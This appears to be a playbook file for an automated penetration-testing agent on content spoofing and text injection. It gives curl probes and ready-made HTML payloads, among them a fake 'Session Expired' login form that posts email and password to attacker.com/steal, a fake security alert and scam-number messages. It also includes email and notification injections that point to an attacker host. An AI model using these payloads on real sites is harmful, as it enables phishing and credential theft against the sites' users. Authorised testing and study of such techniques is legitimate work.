# Content Spoofing / Text Injection

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=content-spoofing&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

Content spoofing (also called content injection or text injection) allows an attacker to inject
arbitrary text or HTML content into a web page that appears to originate from the application.
Unlike XSS, content spoofing does NOT require JavaScript execution — the impact comes from
the victim trusting the spoofed content (phishing, social engineering, defacement).

## When to Use

- Input is reflected on the page but XSS filters strip all script/event handlers
- HTML tags are allowed but only "safe" ones (no script, no event handlers)
- Error pages reflect user input in the message
- 404 pages include the requested path in the response body

## Phase 1 — Detect Reflection Points

```bash
# Test for plain text reflection
curl -s "$TARGET/?error=UNIQUE_STRING_12345" | grep -c "UNIQUE_STRING_12345"

# Test for HTML injection (non-script tags)
curl -s "$TARGET/?msg=<h1>Injected</h1>" | grep -c "<h1>Injected</h1>"

# Test 404 pages
curl -s "$TARGET/UNIQUE_PATH_TEST" | grep -c "UNIQUE_PATH_TEST"

# Test error messages
curl -s "$TARGET/api/users/nonexistent" | grep -i "not found"
```

## Phase 2 — Content Spoofing Payloads

### Fake Login Form Injection
```html
<h2>Session Expired</h2>
<p>Your session has expired. Please log in again:</p>
<form action="https://attacker.com/steal">
  <label>Email:</label><input type="email" name="email"><br>
  <label>Password:</label><input type="password" name="pass"><br>
  <input type="submit" value="Log In">
</form>
```

### Fake Security Warning
```html
<div style="background:#ff0;padding:20px;border:2px solid red">
  <h2>⚠ Security Alert</h2>
  <p>Your account has been compromised. Please verify your identity at:
  <a href="https://attacker.com/verify">https://target.com/verify</a></p>
</div>
```

### Fake Password Reset
```html
<p>Your password has been reset. Your new temporary password is: <b>contact support at +1-555-SCAM</b></p>
```

### Defacement via URL Parameters
```bash
# URL-encoded fake content in error parameter
curl -s "$TARGET/?error=%3Ch1%3EService%20Suspended%3C/h1%3E%3Cp%3EThis%20account%20has%20been%20terminated.%3C/p%3E"
```

## Phase 3 — Email/Notification Injection

```bash
# If the app sends emails with reflected content
curl -s "$TARGET/invite" -d "message=You%20have%20been%20invited.%0A%0AClick%20here%3A%20https%3A%2F%2Fattacker.com"

# Content spoofing in notification templates
curl -s "$TARGET/api/notify" -d "text=Your+order+has+been+cancelled.+Call+555-SCAM+for+refund"
```

## Phase 4 — Validation

```bash
# 1. Inject spoofed content via parameter
curl -s "$TARGET/?msg=%3Ch1%3EAccount%20Suspended%3C/h1%3E%3Cp%3EContact%20support%40attacker.com%3C/p%3E" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem

# 2. Verify the injected content renders as part of the legitimate page
# 3. Confirm no script execution (this is content spoofing, not XSS)
# 4. Document the phishing/social engineering scenario
```

## Severity Classification

| Finding | Severity |
|---|---|
| Fake login form injected on legitimate domain | Medium–High |
| Stored content spoofing on shared pages | Medium |
| Reflected text injection in error messages | Low–Medium |
| Defacement via URL parameters (requires victim to click link) | Low |
| Text reflected but no HTML formatting possible | Informational |

## References

- HackTricks: Content Spoofing / Text Injection
- OWASP: Content Spoofing
- CWE-451: User Interface (UI) Misrepresentation of Critical Information

## Handoff

After confirming content spoofing:
- If HTML tags work → test for XSS escalation with `xss` skill
- If phishing scenario is viable → document social engineering chain
- Run `triage-validation` on the finding
